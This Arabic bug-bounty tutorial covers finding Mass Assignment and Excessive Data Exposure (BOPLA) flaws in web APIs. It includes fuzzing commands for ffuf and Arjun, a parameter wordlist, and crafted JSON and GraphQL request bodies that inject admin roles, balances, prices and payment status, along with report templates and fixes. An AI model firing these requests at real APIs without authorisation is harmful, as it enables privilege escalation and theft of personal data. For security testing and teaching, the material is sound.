> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[06-api-and-modern-web/README|🚀 واجهات API والويب الحديث]] / [[06-api-and-modern-web/01-rest-api/README|📁 01-rest-api]]

---

## الدليل الشامل لصيد ثغرات Mass Assignment و Excessive Data Exposure: من الصفر إلى الاحتراف

بعد أن أتقنت البحث عن BOLA و BFLA، حان الوقت للتعمق في نوعين آخرين من الثغرات شديدي الأهمية. في الحقيقة، هاتان الثغرتان مرتبطتان لدرجة أن OWASP قام بدمجهما في قائمة أهم 10 ثغرات APIs تحت اسم **BOPLA (Broken Object Property Level Authorization)** .

هذا الدليل سيأخذك من الأساسيات النظرية إلى المنهجية العملية المتكاملة لاكتشاف واستغلال هذه الثغرات.

---

### **الجزء الأول: فهم الثغرات (الأساس النظري)**

#### **1.1. ما هي ثغرة Mass Assignment؟**

**Mass Assignment** (وتسمى أيضاً Auto-binding أو Object Injection) هي ثغرة تحدث عندما يقوم إطار العمل (Framework) تلقائياً بربط معاملات الطلب (HTTP Request Parameters) بخصائص الكائن (Object Properties) الداخلي بدون فلترة مناسبة .

**التعريف المبسط:** التطبيق يسمح للمستخدم بإرسال حقول (Fields) إضافية في الطلب، ويقوم تلقائياً بتحديثها في قاعدة البيانات. تخيل أنك تملأ نموذج تسجيل، وتضيف حقل `"is_admin": true` في الطلب، فيقوم النظام بتحديث هذا الحقل ويجعلك مديراً!

**مثال عملي:**
```json
// طلب تسجيل عادي
POST /api/register
{
  "username": "hacker",
  "email": "hacker@evil.com",
  "password": "P@ssw0rd"
}

// طلب تسجيل مع هجوم Mass Assignment
POST /api/register
{
  "username": "hacker",
  "email": "hacker@evil.com",
  "password": "P@ssw0rd",
  "role": "admin",        // حقل غير مصرح به
  "is_admin": true,        // حقل آخر
  "account_balance": 999999 // حلق ساذج لكنه يعمل!
}
```

إذا كان نموذج المستخدم (User Model) يحتوي على هذه الحقول ولم يكن هناك حماية، يصبح المهاجم مديراً للنظام .

#### **1.2. ما هي ثغرة Excessive Data Exposure؟**

**Excessive Data Exposure** (كشف البيانات الزائد) تحدث عندما يعيد الـ API بيانات أكثر من اللازم في الاستجابة، معتمداً على أن الواجهة الأمامية (Frontend) ستقوم بتصفيتها. لكن المهاجم يرى كل شيء في استجابة الـ API .

**التعريف المبسط:** التطبيق يرسل لك كل البيانات الموجودة في قاعدة البيانات (بما فيها الحساسة)، معتقداً أنك لن تراها لأن الواجهة لا تعرضها. لكنك تراها في استجابة الـ API!

**مثال عملي:**
```json
// استجابة لعرض الملف الشخصي
GET /api/users/123

// الاستجابة تعيد كل شيء!
{
  "id": 123,
  "username": "john_doe",
  "email": "john@example.com",
  "password_hash": "$2a$10$XJk7K8m...", // مشكلة!
  "ssn": "123-45-6789",                   // مشكلة كبيرة!
  "credit_card": "4111-1111-1111-1111",   // كارثة!
  "internal_notes": "User is VIP"          // بيانات داخلية
}
```

#### **1.3. كيف تم دمج الثغرتين في BOPLA؟**

في تحديث OWASP API Top 10 لعام 2023، تم دمج الثغرتين تحت اسم **BOPLA (Broken Object Property Level Authorization)** لأن جذرهما واحد: **التحكم المكسور في صلاحيات خصائص الكائن** .

| الثغرة | المشكلة | التأثير |
|--------|---------|---------|
| **Mass Assignment** | تعديل خصائص غير مسموح بها | تغيير الصلاحيات، رفع الرصيد، تخريب بيانات |
| **Excessive Data Exposure** | قراءة خصائص غير مسموح بها | تسريب بيانات حساسة، كشف معلومات داخلية |

**العلاقة بينهما:** الأولى تسمح بـ **الكتابة** (Write) على خصائص غير مصرح بها، والثانية تسمح بـ **القراءة** (Read) لخصائص غير مصرح بها. كلاهما يمثل فشلاً في التحقق من الصلاحية على مستوى خصائص الكائن .

---

### **الجزء الثاني: الاستطلاع وجمع المعلومات (Recon) - ماذا تبحث؟**

قبل البدء في الاختبار، تحتاج إلى جمع معلومات محددة تساعدك في اكتشاف هذه الثغرات.

#### **2.1. اكتشاف نقاط النهاية (Endpoints) المستهدفة**

ركز على نقاط النهاية التي تتعامل مع **إنشاء** أو **تحديث** البيانات (لـ Mass Assignment) وتلك التي **تعرض** البيانات (لـ Excessive Data Exposure).

```bash
# نقاط نهاية إنشاء/تحديث بيانات
cat all_urls.txt | grep -iE "(register|signup|create|update|profile|settings|edit|change|user|account)" > write_endpoints.txt

# نقاط نهاية تعرض بيانات
cat all_urls.txt | grep -iE "(profile|user|account|order|details|info|data|list|get)" > read_endpoints.txt
```

#### **2.2. تحليل استجابات الـ API - اكتشاف Excessive Data Exposure**

هذه الثغرة تُكتشف بتحليل الاستجابات (Responses). كل نقطة نهاية تعيد بيانات للمستخدمين هي مرشح محتمل.

**طريقة العمل:**
1.  سجل دخولك بحساب مستخدم عادي.
2.  تصفح التطبيق بشكل طبيعي وسجل كل استجابات الـ API في Burp Suite.
3.  ركز على الاستجابات التي تحتوي على JSON.
4.  ابحث عن حقول تبدو حساسة أو غير ضرورية:
    - `password_hash`, `password`, `pwd`
    - `ssn`, `national_id`, `passport`
    - `credit_card`, `card_number`, `cvv`
    - `internal_notes`, `admin_notes`, `comments`
    - `role`, `permissions`, `is_admin`
    - `email_verified`, `account_status`
    - `created_at`, `updated_at` (ليست حساسة، لكنها قد تكشف معلومات)

#### **2.3. دراسة هيكل البيانات (Data Model) من الاستجابات**

الاستجابات تعطيك فكرة عن أسماء الحقول الموجودة في قاعدة البيانات. سجل كل الحقول التي تراها في أي استجابة.

```json
// استجابة /api/users/123
{
  "id": 123,
  "username": "john",
  "email": "john@email.com",
  "profile": {
    "first_name": "John",
    "last_name": "Doe",
    "age": 30
  },
  "settings": {
    "theme": "dark",
    "notifications": true
  }
}
```

من هذه الاستجابة، نعرف أن هناك حقولاً مثل:
- `id`, `username`, `email` (على مستوى المستخدم)
- `profile.first_name`, `profile.last_name`, `profile.age` (كائن nested)
- `settings.theme`, `settings.notifications`

هذه الحقول هي مرشحة لاختبار Mass Assignment. جرب إضافتها إلى طلبات تحديث بياناتك!

#### **2.4. البحث عن حقول مخفية باستخدام Fuzzing**

استخدم أدوات لاكتشاف حقول إضافية غير موثقة.

```bash
# استخدام Arjun لاكتشاف باراميترات مخفية في طلبات POST
arjun -u https://api.target.com/api/user/update -m POST --headers "Authorization: Bearer <token>"

# استخدام ffuf مع قائمة باراميترات شائعة
ffuf -u https://api.target.com/api/user/update -X POST -H "Authorization: Bearer <token>" -H "Content-Type: application/json" -d '{"FUZZ":"test"}' -w /path/to/parameters.txt -fc 400
```

**قائمة باراميترات شائعة لاختبار Mass Assignment:**
```
role, roles, permission, permissions, is_admin, admin, is_superuser, superuser, account_type, type, level, access_level, group, groups, is_verified, verified, email_verified, phone_verified, is_active, active, status, is_locked, locked, banned, is_banned, is_deleted, deleted, is_approved, approved, is_moderator, moderator, is_editor, editor, can_delete, can_edit, can_create, can_view, has_access, is_privileged, privilege, is_admin_user, admin_user, account_status, membership_type, membership_level, plan, subscription, subscription_type, is_premium, premium, is_paid, paid, is_trial, trial, credits, balance, points, score, reputation, trust_level, trust_score, is_trusted, trusted, is_flagged, flagged, is_reported, reported, is_blocked, blocked, is_suspended, suspended, is_banned, banned, is_deactivated, deactivated, is_disabled, disabled
```

---

### **الجزء الثالث: منهجية اختبار Mass Assignment خطوة بخطوة**

#### **3.1. تجهيز الحسابات**

ستحتاج إلى:
- **حساب عادي (User A):** لتعديل بياناته
- **حساب مسؤول (Admin):** (إن أمكن) لمعرفة الحقول المتاحة للمسؤولين
- **توكنات المصادقة** لكل حساب

#### **3.2. اختبار نقاط إنشاء الحساب (Registration Endpoints)**

هذه أكثر نقاط النهاية عرضة للثغرة، لأنها تقبل بيانات كثيرة دفعة واحدة .

**الخطوات:**
1.  التقط طلب تسجيل عادي (POST /api/register).
2.  في Burp Repeater، أضف حقولاً مشبوهة إلى نهاية جسم الطلب.
3.  أرسل الطلب وراقب الاستجابة.

```json
// الطلب المعدّل
POST /api/register
{
  "username": "attacker",
  "email": "attacker@evil.com",
  "password": "Passw0rd!",
  "role": "admin",           // هل ستصبح مديراً؟
  "is_admin": true,           // أو هذا؟
  "is_verified": true,        // هل يمكن تخطي التحقق؟
  "account_balance": 999999,  // هل سيكون لديك رصيد؟
  "permissions": ["*"]        // هل تحصل على كل الصلاحيات؟
}
```

**نتائج متوقعة:**
- **200 OK** مع تأكيد إنشاء الحساب → تحقق من صلاحيات الحساب الجديد (هل يمكنه الوصول لمناطق المسؤولين؟)
- **400 Bad Request** قد يعطيك رسالة خطأ تكشف الحقول المسموح بها (مثلاً "Unknown field: is_admin") → هذا تأكيد أن الحقل معروف لكنه ممنوع. جرب حقولاً أخرى.
- **500 Internal Error** قد يكشف معلومات عن بنية البيانات.

#### **3.3. اختبار نقاط تحديث البيانات (Profile Update)**

نقاط تحديث الملف الشخصي هي الهدف الثاني الأكثر شيوعاً.

**الخطوات:**
1.  التقط طلب تحديث بيانات شخصية (PUT /api/user/profile).
2.  أضف حقولاً مشبوهة بنفس الطريقة.

```json
PUT /api/user/profile
{
  "name": "New Name",
  "bio": "This is my bio",
  "role": "admin",           // ترقية نفسك
  "is_premium": true,         // الحصول على مميزات مدفوعة مجاناً
  "email": "hacker@evil.com", // تغيير البريد الإلكتروني (قد يستغل لاستعادة كلمة المرور)
  "email_verified": true,      // تخطي التحقق من البريد
  "password": "newpass123"    // تغيير كلمة المرور (إذا قبلها!)
}
```

#### **3.4. اختبار الحقول المتداخلة (Nested Objects)**

إذا رأيت في الاستجابات حقولاً متداخلة (مثل `profile.first_name`)، جرب إرسالها بنفس الهيكل .

```json
PUT /api/user/profile
{
  "name": "New Name",
  "profile": {
    "first_name": "Hacker",
    "last_name": "Man",
    "age": 25,
    "role": "admin"  // هل يمكن تعديل الدور داخل الكائن المتداخل؟
  }
}
```

أو باستخدام النقطة (Dot Notation) إذا كان الإطار يدعمها:
```json
{
  "name": "New Name",
  "profile.first_name": "Hacker",
  "profile.role": "admin"
}
```

#### **3.5. اختبار نقاط إنشاء الموارد (Resource Creation)**

إذا كان هناك نقاط لإنشاء طلبات شراء، منشورات، مجموعات، إلخ.

```json
POST /api/orders
{
  "product_id": 123,
  "quantity": 1,
  "price": 100,         // هل يمكنك تحديد السعر؟
  "discount": 50,        // أو الخصم؟
  "status": "completed", // هل يمكنك إنهاء الطلب مباشرة؟
  "paid": true          // هل يمكنك تخطي الدفع؟
}
```

#### **3.6. اختبار نقل الصلاحيات (Privilege Escalation via Mass Assignment)**

إذا كان هناك نقطة لإنشاء مجموعات أو فرق عمل:

```json
POST /api/teams
{
  "name": "My Team",
  "owner_id": 123,       // من هو المالك؟ جرب 1 (المسؤول)
  "members": [456, 789],  // أضف مستخدمين آخرين
  "is_private": false,    // غيّر إعدادات الخصوصية
  "permissions": ["manage_team", "delete_team"] // صلاحيات إضافية
}
```

#### **3.7. استخدام أداة Burp Intruder لتخمين الحقول**

1.  التقط طلب تحديث ناجح (مثل PUT /api/user/profile).
2.  أرسله إلى Intruder.
3.  ضع موضع التخمين (Payload Position) على حقل في جسم الطلب.
4.  استخدم قائمة الحقول الشائعة كـ Payload.
5.  حلل النتائج:
    - **200 OK** مع تغيير في البيانات → ثغرة مؤكدة
    - **200 OK** بدون تغيير → قد يعني أن الحقل معروف لكن ليس له تأثير
    - **400 Bad Request** مع رسالة خطأ → قد يكشف معلومات عن الحقول المسموحة

---

### **الجزء الرابع: منهجية اختبار Excessive Data Exposure خطوة بخطوة**

#### **4.1. تحليل استجابات الـ API - الطريقة اليدوية**

1.  سجل دخولك بحساب عادي.
2.  تصفح التطبيق وسجل كل الطلبات في Burp.
3.  ركز على استجابات JSON.
4.  ابحث عن الحقول المشبوهة التي ذكرناها سابقاً.
5.  اسأل نفسك: هل يحتاج المستخدم حقاً إلى رؤية هذا الحقل؟

**مثال تحليلي:**
```json
GET /api/orders/123

{
  "id": 123,
  "product": "Laptop",
  "price": 999.99,
  "quantity": 1,
  "customer": {
    "id": 456,
    "name": "John Doe",
    "email": "john@example.com",
    "phone": "+1234567890",
    "address": "123 Main St",
    "credit_card_last4": "1111",  // هل يحتاج المشتري رؤية هذا؟
    "internal_notes": "VIP customer, call before delivery" // بيانات داخلية!
  }
}
```

هذه استجابة تعرض بيانات حساسة أكثر من اللازم. جرب الوصول إلى نفس نقطة النهاية بحساب مستخدم آخر لتتأكد أن المشكلة ليست فقط في صلاحيات BOLA.

#### **4.2. مقارنة استجابات حسابات مختلفة**

1.  أنشئ حسابين: مستخدم عادي (User A) ومستخدم مميز أو مسؤول (User B) إن أمكن.
2.  سجل استجابات نفس نقطة النهاية لكلا الحسابين.
3.  قارن بين الاستجابات. هل المستخدم العادي يرى نفس البيانات التي يراها المسؤول؟ إذا كان الجواب نعم، فهذه Excessive Data Exposure محتملة.

#### **4.3. اختبار نقاط نهاية القوائم (List Endpoints)**

نقاط نهاية تعيد قوائم (مثل `/api/users`، `/api/orders`) غالباً ما تعرض بيانات أكثر من اللازم.

```json
GET /api/users

[
  {
    "id": 1,
    "username": "admin",
    "email": "admin@example.com",
    "role": "admin",
    "last_login": "2026-02-22T10:00:00Z",
    "ip_address": "192.168.1.1",  // هل يحتاج أي أحد رؤية IP?
    "created_at": "2026-01-01T00:00:00Z"
  },
  {
    "id": 2,
    "username": "user1",
    "email": "user1@example.com",
    "role": "user",
    "last_login": "2026-02-21T15:30:00Z",
    "ip_address": "10.0.0.1",
    "created_at": "2026-01-15T00:00:00Z"
  }
]
```

إذا كان بإمكان مستخدم عادي الوصول إلى هذه القائمة ورؤية عناوين IP وتواريخ آخر تسجيل دخول للمستخدمين الآخرين، فهذه ثغرة.

#### **4.4. استغلال EDE لاكتشاف معرفات (IDs) جديدة لاختبار BOLA**

هذا هو أفضل استخدام لثغرة EDE - كوسيلة مساعدة لاكتشاف BOLA .

**السيناريو:**
1.  تجد نقطة نهاية `/api/orders` تعيد قائمة بالطلبات مع معرفات العملاء.
2.  تلاحظ أن كل طلب يعرض `customer_id`.
3.  تجمع كل `customer_id` من هذه الاستجابة.
4.  تستخدم هذه المعرفات لاختبار BOLA على نقطة `/api/users/{customer_id}`.

```bash
# استخراج جميع معرفات العملاء من استجابة
cat response.json | jq '.[].customer_id' | sort -u > customer_ids.txt

# اختبار BOLA على كل معرف
ffuf -u https://api.target.com/api/users/FUZZ -w customer_ids.txt -H "Authorization: Bearer <token_user>" -fc 403,404
```

#### **4.5. البحث عن نسخ احتياطية وملفات التكوين**

نقاط نهاية قد تعرض ملفات كاملة:
- `/api/backup`
- `/api/export`
- `/api/download?file=config.json`
- `/api/logs`
- `/api/debug`

هذه النقاط قد تعرض بيانات ضخمة دفعة واحدة. جرب الوصول إليها بتوكن مستخدم عادي.

---

### **الجزء الخامس: اختبار BOPLA المتقدم (الجمع بين الثغرتين)**

بما أن OWASP جمع الثغرتين تحت مظلة BOPLA، يمكنك البحث عن سيناريوهات تجمع بينهما .

#### **5.1. السيناريو المتكامل**

1.  **اكتشف EDE:** تجد نقطة `/api/users/123` تعرض `internal_notes: "User is VIP"`.
2.  **استخدم EDE لمعرفة هيكل البيانات:** تعرف أن هناك حقلاً اسمه `internal_notes`.
3.  **اختبر Mass Assignment:** في نقطة تحديث الملف الشخصي، جرب إرسال `{"internal_notes": "Hacked!"}`.
4.  **إذا نجح:** يمكنك الآن **قراءة وتعديل** ملاحظات داخلية لأي مستخدم!

#### **5.2. استخدام GraphQL لاستغلال BOPLA**

GraphQL مثالي لهذه الثغرات لأنه يسمح بطلب حقول محددة .

```graphql
// استعلام عادي
query {
  user(id: 123) {
    name
    email
  }
}

// استعلام خبيث (Excessive Data Exposure)
query {
  user(id: 123) {
    name
    email
    passwordHash
    ssn
    internalNotes
    creditCard
  }
}

// محاولة تعديل (Mass Assignment)
mutation {
  updateUser(id: 123, input: {
    name: "New Name"
    role: "admin"
    isAdmin: true
  }) {
    id
    role
  }
}
```

**نصائح لـ GraphQL:**
- استخدم استعلامات الاستبطان (Introspection) لمعرفة كل الحقول المتاحة.
- ابحث عن حقول تبدو حساسة في الـ Schema.
- جرّب طلب حقول غير موجودة في الواجهة الأمامية.

---

### **الجزء السادس: التوثيق وكتابة التقرير (Reporting)**

#### **6.1. توثيق Mass Assignment**

```
## الثغرة: Mass Assignment في نقطة /api/user/update

الوصف: يمكن للمستخدم العادي ترقية نفسه إلى مسؤول بإضافة حقل "role" في طلب تحديث الملف الشخصي.

الخطوات:
1. سجل دخولك بحساب مستخدم عادي (user@example.com) واحصل على التوكن.
2. أرسل طلب تحديث الملف الشخصي:
   PUT /api/user/update HTTP/1.1
   Authorization: Bearer <token>
   Content-Type: application/json

   {
     "name": "Test User",
     "role": "admin"
   }

3. لاحظ استجابة 200 OK مع تأكيد التحديث.
4. جرب الوصول إلى نقطة /api/admin/users، ونجح الطلب (المستخدم الآن لديه صلاحيات مسؤول).

الدليل: [لقطة شاشة]

التأثير: يمكن للمهاجم ترقية نفسه أو أي مستخدم آخر إلى مسؤول، والتحكم الكامل في النظام.

الإصلاح: استخدم قائمة بيضاء (Whitelist) للحقول المسموح تحديثها. لا تقبل أي حقول إضافية في الطلب.
```

#### **6.2. توثيق Excessive Data Exposure**

```
## الثغرة: Excessive Data Exposure في نقطة /api/users/{id}

الوصف: تعيد نقطة نهاية عرض الملف الشخصي بيانات حساسة أكثر من اللازم، بما في ذلك كلمات مرور مشفرة وملاحظات داخلية.

الخطوات:
1. سجل دخولك بحساب مستخدم عادي.
2. أرسل طلب GET /api/users/123 (حيث 123 هو معرف حسابك).
3. لاحظ الاستجابة تعيد:
   {
     "id": 123,
     "username": "user",
     "email": "user@example.com",
     "password_hash": "$2a$10$XJk7K8m...",
     "internal_notes": "User is under investigation",
     "last_login_ip": "192.168.1.1"
   }
4. هذه البيانات حساسة ولا يجب أن يراها حتى المستخدم نفسه.

الدليل: [لقطة شاشة]

التأثير: يمكن للمهاجم رؤية كلمات مرور مشفرة (قد يتمكن من كسرها)، وملاحظات داخلية قد تكشف معلومات عن المستخدمين الآخرين، وعناوين IP.

الإصلاح: قم بتصفية الاستجابات وأعد فقط الحقول الضرورية. استخدم DTOs (Data Transfer Objects) بدلاً من إرجاع كائنات قاعدة البيانات مباشرة.
```

#### **6.3. إظهار التأثير الحقيقي**

- **Mass Assignment:**
    - ترقية إلى مسؤول (Admin)
    - تغيير رصيد الحساب
    - تعديل صلاحيات مستخدمين آخرين
    - حذف بيانات لا يمكن حذفها عادةً
- **Excessive Data Exposure:**
    - سرقة كلمات مرور مشفرة (قد تُفك)
    - جمع عناوين بريد إلكتروني وبيانات شخصية (PII)
    - كشف ملاحظات داخلية عن الشركة أو المستخدمين
    - معرفة هيكل قاعدة البيانات (يساعد في هجمات أخرى)

---

### **الجزء السابع: قائمة مرجعية (Checklist) للبحث**

| ✔️ | المهمة |
|----|--------|
|  | **Mass Assignment** |
|  | جمعت قائمة بجميع نقاط إنشاء/تحديث البيانات (register, update, create, edit) |
|  | أنشأت قائمة بالحقول المشبوهة (role, is_admin, permissions, balance, إلخ) |
|  | اختبرت نقاط التسجيل بإضافة حقول إضافية |
|  | اختبرت نقاط تحديث الملف الشخصي بإضافة حقول إضافية |
|  | اختبرت الحقول المتداخلة (nested objects) |
|  | اختبرت نقاط إنشاء موارد جديدة (orders, posts, teams) |
|  | استخدمت Burp Intruder لتخمين الحقول المخفية |
|  | **Excessive Data Exposure** |
|  | حللت كل استجابات JSON من التطبيق |
|  | بحثت عن حقول حساسة (password_hash, ssn, credit_card, internal_notes) |
|  | قارنت استجابات حسابات مختلفة (عادي vs مسؤول) |
|  | اختبرت نقاط نهاية القوائم (list endpoints) |
|  | استخدمت EDE لاكتشاف معرفات لاختبار BOLA |
|  | بحثت عن نقاط نهاية التصدير والنسخ الاحتياطي (export, backup) |
|  | **BOPLA المتقدم** |
|  | في GraphQL، استخدمت الاستبطان لاكتشاف كل الحقول |
|  | جربت طلب حقول إضافية في GraphQL |
|  | حاولت تعديل حقول حساسة اكتشفتها من EDE |

---

### **الجزء الثامن: نصائح ذهبية من الخبراء**

1.  **الاستجابات هي كنزك:** أكثر ما ستتعلمه عن هيكل التطبيق يأتي من استجابات الـ API .
2.  **كل حقل تراه في استجابة هو مرشح لاختبار Mass Assignment:** إذا كان موجوداً في الاستجابة، فمن المحتمل أن التطبيق يقبله في الطلبات .
3.  **لا تهمل الحقول التي تبدو غير ضارة:** `email_verified`، `is_active`، `account_status` يمكن استغلالها بطرق ذكية (مثل تخطي التحقق من البريد).
4.  **اختبر على حسابك أولاً:** قبل أن تجرب أي شيء على مستخدمين آخرين، تأكد من أن الثغرة تعمل على حسابك أنت.
5.  **BOPLA غالباً ما تكون حرجة (Critical):** لأنها تجمع بين قراءة وتعديل بيانات حساسة. لا تتردد في رفع درجة الخطورة إذا كان التأثير كبيراً .
6.  **اقرأ الأخطاء (Errors):** رسائل الخطأ مثل `Unknown field 'is_admin'` أو `Field 'role' not allowed` تعطيك معلومات قيمة عن الحقول الموجودة والممنوعة.
7.  **استخدم jq لتحليل JSON:** هذه الأداة ستوفر عليك ساعات من العمل اليدوي.
    ```bash
    # استخراج كل الحقول الفريدة من جميع الاستجابات
    cat responses.json | jq '.. | objects | keys[]' | sort -u
    ```

---

### **الخلاصة النهائية**

الآن لديك منهجية متكاملة للبحث عن ثغرات Mass Assignment و Excessive Data Exposure. تذكر دائماً:

- **Mass Assignment = كتابة (Write) على خصائص غير مسموح بها**
- **Excessive Data Exposure = قراءة (Read) لخصائص غير مسموح بها**
- **BOPLA = الاثنان معاً (قراءة وتعديل)**
- **الاستجابات (Responses) هي دليلك لفهم هيكل البيانات**
- **استخدم الحقول التي تراها في الاستجابات كمرشحات لاختبار Mass Assignment**

ابدأ بتطبيق هذه المنهجية على تطبيقات التدريب مثل OWASP Juice Shop  و crAPI ، ثم انتقل إلى البرامج الحقيقية. كل ثغرة تجدها ستقربك من أول مكافأة لك. بالتوفيق!